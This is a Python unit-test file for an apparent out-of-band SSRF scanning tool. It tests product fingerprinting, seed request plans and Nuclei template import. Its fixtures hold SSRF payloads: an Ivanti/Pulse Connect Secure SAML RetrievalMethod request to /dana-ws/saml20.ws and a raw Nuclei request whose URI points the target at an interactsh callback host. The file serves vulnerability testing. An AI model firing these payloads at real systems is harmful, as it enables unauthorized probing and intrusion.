from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from morphoob.models import CarrierPlan, InjectPoint, StepPlan
from morphoob.orchestrator import Orchestrator, ScanOptions
from morphoob.protocol_seeds import (
    BUILTIN_PROFILES,
    load_nuclei_seed_profiles,
    select_seed_plans,
)

from test_orchestrator import FakeEngine, base_options


class ProtocolSeedTests(unittest.TestCase):
    def test_builtin_product_profile_matches_and_builds_raw_plan(self):
        plans, warnings, matched = select_seed_plans(
            list(BUILTIN_PROFILES),
            base_url="https://pulse.example.test",
            title="Pulse Connect Secure",
            headers_text="Server: nginx",
            body="<title>Pulse Connect Secure</title>",
        )
        self.assertIn("ivanti-saml-retrieval-ssrf", matched)
        self.assertEqual(len(plans), 1, warnings)
        plan = plans[0]
        self.assertEqual(plan.inject.location, "raw")
        self.assertEqual(plan.inject.template, "{url}")
        self.assertEqual(plan.steps[0].method, "POST")
        self.assertEqual(plan.steps[0].path, "/dana-ws/saml20.ws")
        self.assertEqual(plan.steps[0].content_type, "text/xml")
        body = plan.steps[0].body
        self.assertIsInstance(body, str)
        self.assertIn('ds:RetrievalMethod URI="{url}"', body)
        self.assertIn("text/xml", {k.lower(): v for k, v in plan.steps[0].headers.items()}.get("content-type", ""))

    def test_unrelated_title_does_not_trigger_builtin_profile(self):
        plans, warnings, matched = select_seed_plans(
            list(BUILTIN_PROFILES),
            base_url="https://other.example.test",
            title="Some Other Product",
            headers_text="Server: nginx",
            body="<title>Some Other Product</title>",
        )
        self.assertEqual(plans, [])
        self.assertEqual(matched, [])
        self.assertEqual(warnings, [])

    def test_custom_seed_schema_host_and_body_grounding(self):
        profile = {
            "id": "custom-xml-endpoint",
            "match": {"host_regex": r"hidden\.example\.test$", "title_regex": "Hidden API"},
            "requests": [
                {
                    "method": "POST",
                    "path": "/internal/render",
                    "content_type": "application/xml",
                    "headers": {"X-Test": "1"},
                    "body": "<root><img src='{url}'/></root>",
                }
            ],
        }
        plans, warnings, matched = select_seed_plans(
            [profile],
            base_url="https://hidden.example.test",
            title="Hidden API",
            headers_text="",
            body="<title>Hidden API</title>",
        )
        self.assertEqual(matched, ["custom-xml-endpoint"])
        self.assertEqual(len(plans), 1, warnings)
        self.assertEqual(plans[0].steps[0].path, "/internal/render")

    def test_raw_plan_substitutes_canary_url_in_request_body(self):
        def handler(engine, req, prof):
            return {"status": 403, "body": "Not authorized"}

        engine = FakeEngine(handler)
        plan = CarrierPlan(
            title="seed test",
            endpoint_id="SEED:test:POST /soap",
            steps=[
                StepPlan(
                    name="seed",
                    method="POST",
                    path="/soap",
                    content_type="text/xml",
                    body="<root><uri>{url}</uri></root>",
                )
            ],
            inject=InjectPoint(location="raw", path="", template="{url}"),
            source="seed",
        )
        report = Orchestrator(engine, None).execute([plan], base_options())
        self.assertEqual(report.findings[0].classification, "no_callback")
        req = engine.calls[0]
        self.assertIn("<uri>http://oob.test/c/p1</uri>", req.get("body") or "")
        self.assertEqual(
            {k.lower(): v for k, v in (req.get("headers") or {}).items()}.get("content-type"),
            "text/xml",
        )


class NucleiTemplateImportTests(unittest.TestCase):
    def test_raw_nuclei_template_becomes_raw_seed_plan(self):
        import textwrap

        yaml_text = textwrap.dedent(
            """\
            id: CVE-TEST-RAW
            info:
              name: SAML RetrievalMethod SSRF
              severity: high
            http:
              - raw:
                  - |
                    POST /dana-ws/saml20.ws HTTP/1.1
                    Host: {{Hostname}}
                    Content-Type: text/xml

                    <root><ds:RetrievalMethod URI="http://{{interactsh-url}}/x"/></root>
            """
        )
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "tpl.yaml"
            p.write_text(yaml_text, encoding="utf-8")
            profiles, warns = load_nuclei_seed_profiles(p)
        self.assertEqual(warns, [])
        self.assertEqual(len(profiles), 1)
        self.assertEqual(profiles[0]["id"], "nuclei-CVE-TEST-RAW")
        plans, warns, matched = select_seed_plans(
            profiles,
            base_url="https://any.example.test",
            title="whatever",
            headers_text="",
            body="",
        )
        self.assertEqual(warns, [])
        self.assertEqual(matched, ["nuclei-CVE-TEST-RAW"])
        plan = plans[0]
        self.assertEqual(plan.inject.location, "raw")
        self.assertEqual(plan.steps[0].method, "POST")
        self.assertEqual(plan.steps[0].path, "/dana-ws/saml20.ws")
        self.assertIn('URI="{url}/x"', plan.steps[0].body)
        self.assertNotIn("http://http://", plan.steps[0].body)
        self.assertEqual(plan.steps[0].content_type, "text/xml")


class LLMBudgetTests(unittest.TestCase):
    def test_zero_llm_budget_short_circuits_without_network(self):
        from morphoob.llm import LLMClient, LLMSettings

        settings = LLMSettings.from_env(
            enabled=True,
            api_key="dummy",
            base_url="http://127.0.0.1:9/v1",
            model="dummy-model",
        )
        client = LLMClient(settings)
        client.max_calls = 0
        self.assertIsNone(client.chat_json("system", "user"))
        self.assertIn("budget", client.last_error or "")
        self.assertEqual(client.calls, 0)


if __name__ == "__main__":
    unittest.main()
